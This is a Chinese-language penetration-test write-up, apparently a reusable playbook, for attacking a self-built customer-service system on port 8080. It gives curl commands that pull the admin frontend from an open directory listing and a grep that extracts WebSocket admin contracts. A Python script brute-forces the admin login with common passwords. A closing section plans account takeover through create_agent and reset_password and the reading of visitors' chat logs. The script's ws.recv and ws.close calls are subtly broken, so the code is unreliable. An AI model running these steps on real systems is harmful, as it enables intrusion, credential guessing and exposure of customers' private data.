# 自研「客服系统」:8080 暴露面 + 管理面契约泄露（ finding#181）

## 前置条件
- 目标是静态前端 + WebSocket 后端的一套「客服系统」（通常是 Python/pyws 类自研或二开，端口 8080）。
- 静态服务目录列表未关（有 `<pre>` 索引），前端页面/JS 无鉴权即可下载。
- 本机有 HTTP 代理时必须 `--noproxy '*'`，否则回包被改写导致假阴性。

## 步骤 1：确认目录列举（主判据）
 curl -sS --noproxy '*' -D - http://TARGET:8080/
判据：200 + `text/html`，正文是 `<pre>` 目录索引，可见：
 ._admin.html admin.html agent.html chat.html static/ manifest.json
（`._xxx` 是 macOS AppleDouble 元数据文件，是「源码/站点被打包直接丢上服务器」的强指纹，说明多半能继续扒到更多前端/静态资源。）

## 步骤 2：扒管理后台前端 + 提取契约
 for p in admin.html agent.html chat.html manifest.json api/config; do
 echo "== $p"; curl -sS --noproxy '*' -w ' [%{http_code} %{size_download}B]\n' "http://TARGET:8080/$p" -o "/tmp/kf_$(echo $p|tr / _)"; done
 # 把 static/ 下所有 JS 拉下来后统一 grep
 grep -aoE "wss?://[^\"' ]+|type\s*:\s*'[a-z_]+'|(create_agent|reset_password|delete_agent|update_[a-z]+|/api/[a-zA-Z0-9_/]+)" /tmp/kf_*.js /tmp/kf_*.html | sort -u
关注点：
- 登录方式：本项目为 WebSocket `/ws`，明文 JSON `{"type":"login","data":{"name":...,"password":...}}`（密码不经前端哈希，抓包即可见明文）。
- 管理操作契约：`create_agent` / `reset_password` 等 → 一旦拿到任一 admin/agent 会话即可横向造号、改密。
- `GET /api/config` → `{"default_lang":""}`：轻量配置口，用于确认后端存活与语言配置，通常无敏感内容。

## 步骤 3：判定鉴权口径 + 弱口令空间（只做定性，控速）
用 websocket-client 按前端契约发登录帧：
 python3 - <<'EOF'
 import websocket, json
 for pw in ["admin888","admin","123456","admin123","888888"]:
 ws = websocket.create_connection("ws://TARGET:8080/ws", timeout=5)
 ws.send(json.dumps({"type":"login","data":{"name":"admin","password":pw}}))
 print(pw, "->", ws.recv); ws.close
 EOF
判据：
- 失败态：`{"type":"login_error","data":{"message":"账号或密码错误"}}`
- 成功态（若命中）：应为 `{"type":"login_ok"...}` 或带 token/session 的帧 → 直接进管理面。
- 必须带对照组（错误用户 vs 错误密码），避免把「统一错误」误读为「用户不存在」。

## 结论定性
本靶标 5 组弱凭据均失败 → 属于「暴露面 + 管理面契约泄露」（medium），**不是已接管**。
交付时按暴露面写，不要把 `create_agent`/`reset_password` 的能力写成已获得。

## 失败/误判常见原因
- 本机代理污染：忘记 `--noproxy '*'`，/ 返回代理页或 502。
- 多 web root：同一 IP 多端口/多站，用错端口全是 404；先确认 8080 就是客服系统。
- WS 被前置 nginx 拦：握手需带 `Origin`，否则 400/403；用 `websocket.create_connection(..., origin="http://TARGET:8080")`。
- 弱口令判定：失败提示对任何用户都相同（无用户枚举面），不要据此推断用户名有效。

## 下一步（拿到会话后）
- 用管理契约 `create_agent` 造低权客服号 / `reset_password` 改他人密码实现接管；
- 通过 ws 消息通道读取会话列表/访客聊天记录，评估 PII 与是否有资金相关操作链。
